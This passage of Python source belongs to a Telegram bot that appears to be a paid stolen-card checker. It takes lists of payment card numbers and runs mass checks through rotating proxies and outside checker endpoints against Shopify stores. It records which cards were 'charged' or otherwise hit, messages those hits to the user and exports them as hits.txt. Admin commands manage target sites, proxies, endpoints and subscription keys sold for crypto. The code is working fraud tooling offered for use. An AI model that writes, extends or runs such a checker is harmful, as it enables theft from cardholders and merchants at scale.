    try: await pre.delete()
    except: pass
    if dead_cnt > 0:
        await msg.answer(f"{pe('warn')} <b>Preflight:</b> {dead_cnt} dead proxies removed · {len(live_proxies)} live")

    if len(chunks) > 1:
        await msg.answer(f"{pe('box')} <b>Split into {len(chunks)} batch(es)</b> · {total} total · {len(live_proxies)} proxies")

    all_results: List[Dict[str, Any]] = []
    total_counts: Dict[str, int] = {}
    all_hits: List[str] = []

    progress_msg = await msg.answer(fmt_progress(0, total, total_counts, 0), reply_markup=kb_cancel())
    last_edit = 0.0
    sem = asyncio.Semaphore(MASS_CONCURRENCY)
    done = 0

    async def one(cc):
        nonlocal done, last_edit
        if cancel.is_set(): return
        async with sem:
            if cancel.is_set(): return
            proxy = pick_proxy(uid, live_proxies)
            r = await call_checker(cc, proxy, uid)
            cls = r.get("cls", "error")
            with db() as c:
                c.execute(
                    "INSERT INTO logs(uid,cc,cls,response,amount,currency,gateway,site,ts) VALUES (?,?,?,?,?,?,?,?,?)",
                    (uid, cc, cls, str(r.get("response", ""))[:200],
                     float(r.get("amount", 0) or 0), r.get("currency", "USD"),
                     r.get("gateway", "Shopify"), r.get("_site", ""), datetime.now(timezone.utc).isoformat()),
                )
            rec = {"cc": cc, **{k: r.get(k) for k in
                    ("cls", "response", "amount", "currency", "gateway", "time_taken",
                     "receipt_url", "_site", "raw")}}
            all_results.append(rec)
            total_counts[cls] = total_counts.get(cls, 0) + 1

            if is_hit(cls):
                all_hits.append(f"{cc} | {cls} | {r.get('response','')[:80]} | "
                                f"{float(r.get('amount',0) or 0):.2f} {r.get('currency','USD')} | {r.get('_site','')}")

            # ── Immediate DM on CHARGED during mass ──
            if cls == "charged":
                try: await bot.send_message(uid, fmt_immediate_hit(cc, r))
                except Exception as e: log.warning(f"immediate DM: {e}")

            if is_hit(cls):
                asyncio.create_task(notify_hit(uid, username, cc, r))

            done += 1
            now = time.time()
            if now - last_edit >= MASS_EDIT_INTERVAL:
                last_edit = now
                chunk_info = f"chunk {min((done // batch_limit) + 1, len(chunks))}/{len(chunks)}" if len(chunks) > 1 else None
                try:
                    await progress_msg.edit_text(
                        fmt_progress(done, total, total_counts, now - grand_start, chunk_info),
                        reply_markup=kb_cancel())
                except TelegramBadRequest: pass

    try:
        await asyncio.gather(*(one(c) for c in cards))
    finally:
        _mass_tasks.pop(msg.chat.id, None)
        try: await progress_msg.edit_reply_markup(reply_markup=None)
        except: pass
        elapsed = time.time() - grand_start
        summary = fmt_summary(total, total_counts, elapsed, all_hits, skipped=skipped)
        try: await progress_msg.edit_text(summary)
        except: await msg.answer(summary)

        # Hits file
        if all_hits:
            content = "\n".join(all_hits).encode()
            await msg.answer_document(
                BufferedInputFile(content, filename="hits.txt"),
                caption=f"{pe('gem')} <b>{len(all_hits)} hit(s)</b>")

        # Session overview file
        if all_results:
            overview = fmt_session_overview(uid, username, total, total_counts, elapsed, all_results)
            await msg.answer_document(
                BufferedInputFile(overview.encode("utf-8", "ignore"),
                                  filename=f"xchecker_session_{int(time.time())}.txt"),
                caption=f"{pe('box')} <b>Session Overview</b> · {total} cards · {len(all_hits)} hit(s)")

# ══════════════════════════════════════════════════════════════════════════════
#  BULK HELPERS
# ══════════════════════════════════════════════════════════════════════════════
def _extract_site_candidates(raw: str) -> List[str]:
    out = []
    for line in re.split(r"[\r\n,;]+", raw or ""):
        s = line.strip()
        if not s or s.startswith("#"): continue
        s2 = re.sub(r"^https?://", "", s, flags=re.IGNORECASE)
        s2 = s2.split("/")[0].strip()
        # Accept hostname with optional :port
        if re.match(r"^[A-Za-z0-9.-]+(:[0-9]{1,5})?$", s2) and "." in s2:
            out.append(s)
    return out

def _extract_endpoint_candidates(raw: str) -> List[str]:
    out = []
    for line in re.split(r"[\r\n,;]+", raw or ""):
        s = line.strip()
        if not s or s.startswith("#"): continue
        if "." in s or ":" in s: out.append(s)
    return out

async def _bulk_add_sites(msg: Message, raw: str, uid: int):
    sites = [s.strip() for s in re.split(r"[\r\n,;]+", raw) if s.strip() and not s.strip().startswith("#")]
    if not sites: return await msg.answer(f"{pe('error1')} No sites found")
    added = revived = failed = 0
    for s in sites:
        r = add_site(s, uid)
        if r == "added": added += 1
        elif r == "revived": revived += 1
        else: failed += 1
    lines = [f"{pe('globe')} <b>Sites Added</b>\n{divider()}"]
    if added: lines.append(f"✅ New: <b>{added}</b>")
    if revived: lines.append(f"🔄 Revived: <b>{revived}</b>")
    if failed: lines.append(f"❌ Invalid: <b>{failed}</b>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines))

async def _bulk_del_sites(msg: Message, raw: str, uid: int):
    sites = [s.strip() for s in re.split(r"[\r\n,;]+", raw) if s.strip()]
    if not sites: return await msg.answer(f"{pe('error1')} No sites found")
    deleted = missing = 0
    for s in sites:
        if del_site(s): deleted += 1
        else: missing += 1
    await msg.answer(
        f"{pe('cross')} <b>Sites Deleted</b>\n{divider()}\n"
        f"✅ Deleted: <b>{deleted}</b>\n❌ Not found: <b>{missing}</b>\n{divider()}\n{pe('user')} {DEV_TAG}")

async def _bulk_add_proxies(msg: Message, raw: str, uid: int):
    proxies = parse_proxies(raw)
    if not proxies: return await msg.answer(f"{pe('error1')} No valid proxies")
    m = await msg.answer(f"{pe('loading')} <b>Validating {len(proxies)} proxies...</b>")
    live, dead = await validate_and_save_proxies(uid, proxies)
    await m.edit_text(
        f"{pe('check')} <b>Proxy Validator · Done</b>\n{divider()}\n"
        f"{pe('approve2')} <b>LIVE</b> · {len(live)}\n"
        f"{pe('decline1')} <b>DEAD</b> · {len(dead)}\n{divider()}\n{pe('user')} {DEV_TAG}")

async def _bulk_add_endpoints(msg: Message, raw: str, uid: int):
    items = _extract_endpoint_candidates(raw)
    if not items: return await msg.answer(f"{pe('error1')} No endpoint URLs found")
    added = exists = invalid = 0
    for it in items:
        r = add_endpoint(it, uid)
        if r == "added": added += 1
        elif r == "exists": exists += 1
        else: invalid += 1
    lines = [f"{pe('globe')} <b>Endpoints Added</b>\n{divider()}"]
    if added: lines.append(f"✅ New: <b>{added}</b>")
    if exists: lines.append(f"🔄 Already existed: <b>{exists}</b>")
    if invalid: lines.append(f"❌ Invalid: <b>{invalid}</b>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines))

async def _bulk_del_endpoints(msg: Message, raw: str, uid: int):
    items = _extract_endpoint_candidates(raw)
    if not items: return await msg.answer(f"{pe('error1')} No endpoints given")
    deleted = missing = 0
    for it in items:
        if del_endpoint(it): deleted += 1
        else: missing += 1
    await msg.answer(
        f"{pe('cross')} <b>Endpoints Deleted</b>\n{divider()}\n"
        f"✅ Deleted: <b>{deleted}</b>\n❌ Not found: <b>{missing}</b>\n{divider()}\n{pe('user')} {DEV_TAG}")

async def _process_document(doc, msg: Message, uid: int):
    try:
        if doc.file_size and doc.file_size > MAX_DOC_SIZE_MB * 1024 * 1024:
            return await msg.answer(f"{pe('warn')} File too large (max {MAX_DOC_SIZE_MB}MB)")
        buf = await bot.download(doc.file_id)
        raw = buf.read().decode("utf-8", "ignore")
    except Exception as e:
        return await msg.answer(f"{pe('error1')} File error: {esc(e)}")
    fname = (doc.file_name or "").lower()

    if "endpoint" in fname and is_admin(uid): return await _bulk_add_endpoints(msg, raw, uid)
    if "site" in fname and is_admin(uid): return await _bulk_add_sites(msg, raw, uid)
    if "proxy" in fname: return await _bulk_add_proxies(msg, raw, uid)

    cards = parse_cards(raw)
    if cards: return await do_mass(msg, cards, uid)
    if is_admin(uid):
        sc = _extract_site_candidates(raw)
        if sc: return await _bulk_add_sites(msg, raw, uid)
    proxies = parse_proxies(raw)
    if proxies: return await _bulk_add_proxies(msg, raw, uid)
    await msg.answer(f"{pe('error1')} No valid data found (cards/sites/proxies/endpoints)")

# ══════════════════════════════════════════════════════════════════════════════
#  /start ANIMATION
# ══════════════════════════════════════════════════════════════════════════════
async def _start_flow(msg: Message, uid: int, username: str, full_name: str):
    ensure_user(uid, username or "", full_name or "")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Access Restricted</b>", reply_markup=force_join_kb())
    m = await msg.answer(f"<code>{SPIN[0]} initializing...</code>")
    for i, frame in enumerate(SPIN[1:], start=1):
        await asyncio.sleep(0.5)
        pct = int((i + 1) * 25)
        try: await m.edit_text(f"<code>{frame} loading... {_bar(pct)} {pct}%</code>")
        except: pass
    try: await m.delete()
    except: pass
    frames = fmt_start_frames(uid)
    vid = random.choice(VIDEOS)
    try: sent = await msg.answer_video(video=vid, caption=frames[0])
    except: sent = await msg.answer(frames[0])
    for fr in frames[1:]:
        await asyncio.sleep(0.9)
        try: await sent.edit_caption(caption=fr)
        except: pass
    try: await sent.edit_reply_markup(reply_markup=start_kb(uid))
    except: pass

@router.message(CommandStart())
async def cmd_start(msg: Message):
    uid = msg.from_user.id
    _pending_state.pop(uid, None)
    await _start_flow(msg, uid, msg.from_user.username or "", msg.from_user.full_name or "")

# ══════════════════════════════════════════════════════════════════════════════
#  USER COMMANDS
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("sh"))
async def cmd_sh(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        return await msg.answer("Usage: <code>/sh &lt;cc&gt;</code>")
    cards = parse_cards(arg[1])
    if not cards: return await msg.answer(f"{pe('error1')} Invalid card format")
    if len(cards) == 1: await do_single(msg, cards[0], uid)
    else: await do_mass(msg, cards, uid)

@router.message(Command("msh"))
async def cmd_msh(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        if msg.reply_to_message and msg.reply_to_message.document:
            return await _process_document(msg.reply_to_message.document, msg, uid)
        return await msg.answer("Usage: <code>/msh &lt;list&gt;</code> or upload .txt")
    cards = parse_cards(arg[1])
    if not cards: return await msg.answer(f"{pe('error1')} No valid cards")
    await do_mass(msg, cards, uid)

@router.message(Command("bin"))
async def cmd_bin(msg: Message):
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2 or not re.sub(r"\D", "", arg[1])[:6]:
        return await msg.answer("Usage: <code>/bin &lt;6 digits&gt;</code>")
    b = re.sub(r"\D", "", arg[1])[:6]
    info = await lookup_bin(b)
    if "error" in info: return await msg.answer(f"{pe('error1')} BIN not found")
    await msg.answer(
        f"{pe('gem')} <b>BIN {b}</b>\n{divider()}\n"
        f"{pe('diamond')} <b>Brand</b> · {esc(info.get('brand', 'N/A'))}\n"
        f"{pe('star')} <b>Level</b> · {esc(info.get('level', 'N/A'))}\n"
        f"{pe('check')} <b>Type</b> · {esc(info.get('type', 'N/A'))}\n"
        f"{pe('bank')} <b>Bank</b> · {esc(info.get('bank', 'N/A'))}\n"
        f"{pe('globe')} <b>Country</b> · {info.get('flag', '🌍')} {esc(info.get('country', 'N/A'))}\n"
        f"{divider()}\n{pe('user')} {DEV_TAG}")

@router.message(Command("plans"))
async def cmd_plans(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    await msg.answer(fmt_plans())

@router.message(Command("plan", "profile"))
async def cmd_plan(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    await msg.answer(fmt_profile(msg.from_user.id))

@router.message(Command("buy"))
async def cmd_buy(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    await msg.answer(
        f"{pe('card')} <b>Buy Plans</b>\n{divider()}\n"
        f"{pe('diamond')} Crypto only · USDT / TON\n"
        f"{pe('send')} Contact · {DEV_TAG}\n{divider()}\n"
        f"Use <code>/redeem KEY</code> after purchase.")

@router.message(Command("proxy", "setproxy"))
async def cmd_setproxy(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "setproxy"}
        return await msg.answer(
            f"{pe('plus')} <b>Send proxy list (one per line) or upload .txt</b>\nUse /cancel to abort.")
    p = norm_proxy(arg[1].strip())
    if not p: return await msg.answer(f"{pe('error1')} Invalid proxy")
    m = await msg.answer(f"{pe('loading')} <b>Validating proxy...</b>")
    live, dead = await validate_and_save_proxies(uid, [p])
    await m.edit_text(
        f"{pe('check')} <b>Proxy Saved</b>\n{divider()}\n"
        f"{pe('approve2')} <b>Live</b> · {len(live)} · {pe('decline1')} <b>Dead</b> · {len(dead)}\n"
        f"{divider()}\n{pe('user')} {DEV_TAG}")

@router.message(Command("cancel"))
async def cmd_cancel(msg: Message):
    _pending_state.pop(msg.from_user.id, None)
    ev = _mass_tasks.get(msg.chat.id)
    if ev:
        ev.set()
        await msg.answer(f"{pe('cross')} <b>Cancelling...</b>")
    else: await msg.answer("Nothing running")

@router.message(Command("feedback"))
async def cmd_feedback(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/feedback &lt;text&gt;</code>")
    text = arg[1].strip()[:1000]
    fb = get_setting("feedback_group", "")
    if fb:
        try:
            cid = int(fb) if str(fb).lstrip("-").isdigit() else fb
            await bot.send_message(
                cid,
                f"{pe('chat')} <b>Feedback</b>\n{divider()}\n"
                f"{pe('user')} <b>from</b> · {esc(msg.from_user.full_name or 'User')}\n"
                f"{pe('tag')} <b>username</b> · @{esc(msg.from_user.username or 'N/A')}\n"
                f"{pe('box')} <b>id</b> · {uid}\n{divider()}\n"
                f"{esc(text)}\n{divider()}\n{pe('user')} {DEV_TAG}")
        except Exception as e: log.warning(f"feedback: {e}")
    await msg.answer(f"{pe('check')} <b>Feedback sent</b>")

@router.message(Command("redeem"))
async def cmd_redeem(msg: Message):
    uid = msg.from_user.id
    ensure_user(uid, msg.from_user.username or "", msg.from_user.full_name or "")
    _pending_state.pop(uid, None)
    if get_setting("bot_locked", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('error1')} <b>Bot is locked</b>")
    if get_setting("maintenance", "0") == "1" and not is_admin(uid):
        return await msg.answer(f"{pe('warn')} <b>Maintenance mode</b>")
    if not await check_force_sub(uid):
        return await msg.answer(f"{pe('warn')} <b>Join required channels first</b>", reply_markup=force_join_kb())
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/redeem KEY</code>")
    code = arg[1].strip().upper()
    with db() as c:
        r = c.execute("SELECT * FROM keys WHERE code=?", (code,)).fetchone()
        if not r: return await msg.answer(f"{pe('error1')} <b>Redeem · Failed</b>\n<blockquote>Key not found</blockquote>")
        if r["used"] >= r["max_uses"]:
            return await msg.answer(f"{pe('error1')} <b>Redeem · Failed</b>\n<blockquote>Key fully used</blockquote>")
        plan_key = resolve_plan(r["plan"]) or "free"
        days = max(0, int(r["days"] or 0))
        c.execute("UPDATE keys SET used=used+1 WHERE code=?", (code,))
        exp = (datetime.now(timezone.utc) + timedelta(days=days)).isoformat()
        c.execute("UPDATE users SET plan=?, expires_at=? WHERE uid=?", (plan_key, exp, uid))
    display_name = (get_plans().get(plan_key, {}).get("name") or plan_key)
    await msg.answer(
        f"{pe('check')} <b>Redeem · Success</b>\n{divider()}\n"
        f"{pe('crown')} <b>Plan</b> · {esc(display_name)}\n"
        f"{pe('clock')} <b>Days</b> · {days}\n{divider()}\n{pe('user')} {DEV_TAG}")

# ══════════════════════════════════════════════════════════════════════════════
#  ADMIN COMMANDS
# ══════════════════════════════════════════════════════════════════════════════
@router.message(Command("admin"))
async def cmd_admin(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    _pending_state.pop(uid, None)
    await msg.answer(admin_text(), reply_markup=admin_kb())

@router.message(Command("testapi"))
async def cmd_testapi(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    test_card = normalize_cc(get_setting("test_card", DEFAULT_TEST_CARD)) or DEFAULT_TEST_CARD
    site = pick_site(uid) or ""
    proxies = get_live_proxies(uid)
    proxy = random.choice(proxies) if proxies else ""
    endpoint = pick_endpoint()
    params = {"cc": test_card, "site": site, "proxy": proxy}
    url = endpoint + "?" + urllib.parse.urlencode(params, safe="|")
    m = await msg.answer(f"{pe('loading')} <b>Testing API…</b>\n<code>{esc(url[:200])}</code>")
    try:
        async with http().get(url) as r:
            text = await r.text(errors="ignore")
            http_status = r.status
    except Exception as e:
        return await m.edit_text(f"{pe('error1')} <b>Request failed</b>\n<code>{esc(str(e)[:300])}</code>")
    out = (
        f"{pe('globe')} <b>API Test</b>\n{divider()}\n"
        f"{pe('bolt')} <b>Endpoint</b> · <code>{esc(endpoint)}</code>\n"
        f"{pe('globe')} <b>Site</b> · <code>{esc(site or 'NONE')}</code>\n"
        f"{pe('card')} <b>Test Card</b> · <code>{esc(test_card)}</code>\n"
        f"{pe('check')} <b>HTTP</b> · <code>{http_status}</code>\n{divider()}\n"
        f"<b>Raw Response:</b>\n<code>{esc(text[:1500])}</code>\n{divider()}\n"
        f"{pe('user')} {DEV_TAG}")
    await m.edit_text(out[:4000])

@router.message(Command("addsite"))
async def cmd_addsite(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "addsite"}
        return await msg.answer(f"{pe('globe')} <b>Add Site(s)</b>\n{divider()}\nSend one per line / .txt.\nUse /cancel to abort.")
    await _bulk_add_sites(msg, arg[1], uid)

@router.message(Command("sites"))
async def cmd_sites(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    rows = get_sites_all()
    if not rows: return await msg.answer(f"{pe('error1')} No sites configured")
    lines = [f"{pe('globe')} <b>Sites ({len(rows)})</b>\n{divider()}"]
    for r in rows[:50]:
        st = r["status"]
        review = " ⚠️" if r.get("needs_review") else ""
        icon = "🟢" if st == "live" else ("🔴" if st == "dead" else "⚪")
        price = r["price"] or 0
        price_str = f"{price:.2f} {r['currency']}" if price > 0 else "—"
        lines.append(f"{icon}{review} <code>{esc(r['url'])}</code> · <b>{price_str}</b>")
    if len(rows) > 50: lines.append(f"<i>... and {len(rows)-50} more</i>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines)[:4000])

@router.message(Command("reviewsites"))
async def cmd_reviewsites(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    with db() as c:
        rows = c.execute(
            "SELECT url, review_reason, review_token FROM sites WHERE needs_review=1 ORDER BY flagged_at DESC LIMIT 20"
        ).fetchall()
    if not rows:
        return await msg.answer(f"{pe('check')} <b>No sites pending review</b>")
    for r in rows:
        token = r["review_token"] or ""
        kb = InlineKeyboardMarkup(inline_keyboard=[[
            pbtn("✓ Keep", icon="check", color="success", callback_data=f"site_keep:{token}"),
            pbtn("✗ Delete", icon="cross", color="danger", callback_data=f"site_del:{token}"),
        ]])
        await msg.answer(
            f"{pe('warn')} <b>Pending Review</b>\n{divider()}\n"
            f"{pe('globe')} <code>{esc(r['url'])}</code>\n"
            f"{pe('error1')} {esc(str(r['review_reason'])[:200])}",
            reply_markup=kb)

@router.message(Command("delsite"))
async def cmd_delsite(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "delsite"}
        return await msg.answer(f"{pe('cross')} <b>Remove Site(s)</b>\nSend one per line / .txt.\nUse /cancel to abort.")
    await _bulk_del_sites(msg, arg[1], uid)

@router.message(Command("checksites"))
async def cmd_checksites(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    rows = get_sites_all()
    if not rows: return await msg.answer(f"{pe('error1')} No sites configured")

    test_card = normalize_cc(get_setting("test_card", DEFAULT_TEST_CARD))
    if not test_card:
        return await msg.answer(f"{pe('error1')} <b>Invalid test card in settings</b>\nUse /setsitecard")

    test_proxy = get_setting("test_proxy", "")
    if not test_proxy:
        owner_proxies = get_live_proxies(OWNER_ID)
        if owner_proxies: test_proxy = random.choice(owner_proxies)

    total = len(rows)
    m = await msg.answer(
        f"{pe('loading')} <b>API Site Check · 0/{total}</b>\n"
        f"<blockquote>Test card: <code>{esc(test_card)}</code>\n"
        f"Proxy: <code>{esc(test_proxy or 'none')}</code></blockquote>")

    results: List[Dict[str, Any]] = []
    done = 0
    last_edit = 0.0
    sem = asyncio.Semaphore(SITE_CHECK_CONC)

    async def one(row):
        nonlocal done, last_edit
        site_url = row["url"]
        async with sem:
            res = await check_site_via_api(site_url, test_card, test_proxy)
        info = determine_site_status(res)
        removed = False
        if info["status"] == "dead":
            del_site(site_url)
            removed = True
        else:
            update_site_check(site_url, info["status"], info["price"], info["currency"])
        results.append({"url": site_url, "status": info["status"], "removed": removed,
                        "price": info["price"], "currency": info["currency"],
                        "cls": res.get("cls", "error"), "response": res.get("response", "")})
        done += 1
        now = time.time()
        if now - last_edit >= 2.0 and done < total:
            last_edit = now
            try:
                await m.edit_text(f"{pe('loading')} <b>API Site Check · {done}/{total}</b>\n<code>{_bar(done * 100 / total)}</code>")
            except TelegramBadRequest: pass

    await asyncio.gather(*(one(r) for r in rows))

    live_cnt = sum(1 for r in results if r["status"] == "live")
    dead_cnt = sum(1 for r in results if r["status"] == "dead")
    unknown_cnt = sum(1 for r in results if r["status"] == "unknown")

    def sort_key(r):
        order = {"live": 0, "unknown": 1, "dead": 2}
        return (order.get(r["status"], 3), -r["price"])
    results.sort(key=sort_key)

    lines = [
        f"{pe('check')} <b>Site Check Complete</b>\n{divider()}",
        f"🟢 Live: <b>{live_cnt}</b> · ⚪ Unknown: <b>{unknown_cnt}</b> · 🔴 Dead: <b>{dead_cnt}</b> (auto-removed)",
        divider(),
    ]
    for r in results[:30]:
        if r["status"] == "live":
            icon = "🟢"; price_str = f"{r['price']:.2f} {r['currency']}" if r["price"] > 0 else "—"
        elif r["status"] == "dead": icon = "🔴"; price_str = "removed"
        else: icon = "⚪"; price_str = r["cls"]
        lines.append(f"{icon} <code>{esc(r['url'])}</code> · <b>{price_str}</b>")
    if len(results) > 30: lines.append(f"<i>... and {len(results)-30} more</i>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")

    out = "\n".join(lines)[:4000]
    try: await m.edit_text(out)
    except: await msg.answer(out)

@router.message(Command("setsitecard"))
async def cmd_setsitecard(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        cur = get_setting("test_card", DEFAULT_TEST_CARD)
        return await msg.answer(
            f"{pe('card')} <b>Test Card</b>\nCurrent: <code>{esc(cur)}</code>\n"
            f"Usage: <code>/setsitecard 4111111111111111|12|30|123</code>")
    cc = normalize_cc(arg[1].strip())
    if not cc: return await msg.answer(f"{pe('error1')} Invalid card format")
    set_setting("test_card", cc)
    await msg.answer(f"{pe('check')} <b>Test card set</b>\n<code>{esc(cc)}</code>")

@router.message(Command("setsiteproxy"))
async def cmd_setsiteproxy(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        cur = get_setting("test_proxy", "")
        return await msg.answer(
            f"{pe('globe')} <b>Test Proxy</b>\nCurrent: <code>{esc(cur or 'none')}</code>\n"
            f"Usage: <code>/setsiteproxy host:port:user:pass</code>\nSend <code>-</code> to clear.")
    raw = arg[1].strip()
    if raw == "-":
        set_setting("test_proxy", "")
        return await msg.answer(f"{pe('check')} Test proxy cleared")
    p = norm_proxy(raw)
    if not p: return await msg.answer(f"{pe('error1')} Invalid proxy")
    set_setting("test_proxy", p)
    await msg.answer(f"{pe('check')} <b>Test proxy set</b>\n<code>{esc(p)}</code>")

@router.message(Command("addendpoint"))
async def cmd_addendpoint(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "endpoint_add"}
        return await msg.answer(
            f"{pe('globe')} <b>Add Endpoint(s)</b>\n{divider()}\n"
            f"Send one per line / .txt.\nExample: <code>http://103.83.87.12:8081/</code>\nUse /cancel to abort.")
    await _bulk_add_endpoints(msg, arg[1], uid)

@router.message(Command("delendpoint"))
async def cmd_delendpoint(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2:
        _pending_state[uid] = {"type": "endpoint_del"}
        return await msg.answer(f"{pe('cross')} <b>Remove Endpoint(s)</b>\nSend one per line / .txt.\nUse /cancel to abort.")
    await _bulk_del_endpoints(msg, arg[1], uid)

@router.message(Command("endpoints"))
async def cmd_endpoints(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    rows = get_endpoints_all()
    if not rows: return await msg.answer(f"{pe('error1')} No endpoints configured")
    lines = [f"{pe('globe')} <b>Endpoints ({len(rows)})</b>\n{divider()}"]
    for r in rows[:30]:
        st = "🟢" if r["enabled"] else "🔴"
        lines.append(f"{st} <code>{esc(r['url'])}</code>")
    if len(rows) > 30: lines.append(f"<i>... and {len(rows)-30} more</i>")
    lines.append(f"{divider()}\n{pe('user')} {DEV_TAG}")
    await msg.answer("\n".join(lines)[:4000])

@router.message(Command("channels"))
async def cmd_channels(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    await msg.answer(f"{pe('send')} <b>Channels & Force Join</b>\n{divider()}", reply_markup=channels_kb())

@router.message(Command("giveplan"))
async def cmd_giveplan(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split()
    if len(arg) < 4: return await msg.answer("Usage: <code>/giveplan &lt;uid&gt; &lt;plan&gt; &lt;days&gt;</code>")
    try: u, plan_raw, days = int(arg[1]), arg[2].lower(), int(arg[3])
    except ValueError: return await msg.answer("Invalid args")
    if days <= 0: return await msg.answer(f"{pe('error1')} Days must be > 0")
    plan_key = resolve_plan(plan_raw)
    if not plan_key:
        return await msg.answer(f"{pe('error1')} Unknown plan: {esc(plan_raw)}\nValid: free, prem, max, unl")
    exp = (datetime.now(timezone.utc) + timedelta(days=days)).isoformat()
    with db() as c: c.execute("UPDATE users SET plan=?, expires_at=? WHERE uid=?", (plan_key, exp, u))
    await msg.answer(f"{pe('check')} <b>Gave {esc(plan_key)} ({days}d) to</b> <code>{u}</code>")

@router.message(Command("givecredit"))
async def cmd_givecredit(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split()
    if len(arg) < 3: return await msg.answer("Usage: <code>/givecredit &lt;uid&gt; &lt;amt&gt;</code>")
    try: u, amt = int(arg[1]), int(arg[2])
    except ValueError: return await msg.answer("Invalid args")
    if amt <= 0: return await msg.answer(f"{pe('error1')} Amount must be > 0")
    with db() as c: c.execute("UPDATE users SET credits=credits+? WHERE uid=?", (amt, u))
    await msg.answer(f"{pe('gem')} <b>+{amt} credits to</b> <code>{u}</code>")

@router.message(Command("ban"))
async def cmd_ban(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=2)
    if len(arg) < 2: return await msg.answer("Usage: <code>/ban &lt;uid&gt; [reason]</code>")
    try: u = int(arg[1])
    except ValueError: return await msg.answer("Invalid uid")
    reason = arg[2] if len(arg) > 2 else "No reason"
    with db() as c: c.execute("UPDATE users SET banned=1, ban_reason=? WHERE uid=?", (reason, u))
    await msg.answer(f"{pe('ban')} <b>Banned</b> <code>{u}</code>")

@router.message(Command("unban"))
async def cmd_unban(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/unban &lt;uid&gt;</code>")
    try: u = int(arg[1])
    except ValueError: return await msg.answer("Invalid uid")
    with db() as c: c.execute("UPDATE users SET banned=0, ban_reason='' WHERE uid=?", (u,))
    await msg.answer(f"{pe('check')} <b>Unbanned</b> <code>{u}</code>")

@router.message(Command("broadcast"))
async def cmd_broadcast(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
    arg = (msg.text or "").split(maxsplit=1)
    if len(arg) < 2: return await msg.answer("Usage: <code>/broadcast &lt;text&gt;</code>")
    with db() as c: uids = [r["uid"] for r in c.execute("SELECT uid FROM users").fetchall()]
    ok = 0
    for u in uids:
        try: await bot.send_message(u, arg[1]); ok += 1
        except: pass
        await asyncio.sleep(BROADCAST_DELAY)
    await msg.answer(f"{pe('send')} <b>Sent to</b> {ok}/{len(uids)}")

@router.message(Command("keygen"))
async def cmd_keygen(msg: Message, uid: int = None):
    uid = uid if uid is not None else msg.from_user.id
    if not is_admin(uid): return
